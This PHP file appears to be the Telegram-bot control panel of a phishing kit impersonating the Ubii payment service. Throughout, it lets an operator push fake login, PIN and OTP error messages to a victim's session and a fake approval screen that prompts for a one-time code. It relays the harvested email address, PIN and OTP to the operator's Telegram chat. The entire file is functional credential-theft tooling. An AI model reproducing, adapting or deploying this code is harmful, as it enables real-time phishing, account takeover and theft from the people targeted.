<?php
require_once __DIR__ . '/config.php';

$raw = file_get_contents('php://input');
$update = json_decode($raw ?: '', true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = $cb['id'] ?? '';
$data = $cb['data'] ?? '';
$messageId = $cb['message']['message_id'] ?? null;

// Formato esperado: action:<tipo>:<session_id>
$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => 'Acción no reconocida',
    ]);
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId])) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => 'Sesión no encontrada',
        'show_alert' => true,
    ]);
    exit;
}

$s = &$sessions[$sessionId];
$s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
$s['updated_at'] = date('Y-m-d H:i:s');

$feedbackText = 'Listo';
$statusLabel = '';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'login';
        $s['error_message'] = 'El correo electrónico o la contraseña no son correctos. Inténtalo de nuevo.';
        $feedbackText = 'Enviado: Error login';
        $statusLabel = '❌ Error login enviado al usuario';
        break;

    case 'error_pin':
        $s['command'] = 'error_pin';
        $s['status'] = 'pin';
        $s['error_message'] = 'El PIN de 6 dígitos ingresado es incorrecto. Verifica e inténtalo de nuevo.';
        $feedbackText = 'Enviado: Error PIN';
        $statusLabel = '❌ Error PIN enviado al usuario';
        break;

    case 'pedir_otp':
        $s['command'] = 'pedir_otp';
        $s['status'] = 'congrats_identity';
        $s['error_message'] = '';
        $feedbackText = 'Enviado: Pedir OTP (Felicitaciones + Verificación)';
        $statusLabel = '🎉 Solicitud aprobada (confeti) -> Identidad -> Selección método';
        break;

    case 'error_otp':
        $s['command'] = 'error_otp';
        $s['status'] = 'otp_entry';
        $s['error_message'] = 'El código de verificación ingresado no es válido o ha expirado.';
        $feedbackText = 'Enviado: Error OTP';
        $statusLabel = '❌ Error OTP enviado al usuario';
        break;

    default:
        $feedbackText = 'Acción inválida';
        break;
}

save_sessions($sessions);

telegram_request('answerCallbackQuery', [
    'callback_query_id' => $callbackId,
    'text' => $feedbackText,
]);

$updatedMsg = "🎛️ <b>Control de sesión Ubii</b>\n"
            . "🆔 Sesión: <code>{$sessionId}</code>\n"
            . "📧 Correo: <code>" . htmlspecialchars($s['email'], ENT_QUOTES) . "</code>\n"
            . "📌 PIN: <code>" . htmlspecialchars($s['pin'], ENT_QUOTES) . "</code>\n"
            . "🔢 Último OTP: <code>" . htmlspecialchars($s['otp'], ENT_QUOTES) . "</code>\n"
            . "📡 Última acción: <b>{$statusLabel}</b>";

send_session_control_message($sessionId, $updatedMsg, $messageId);

echo 'OK';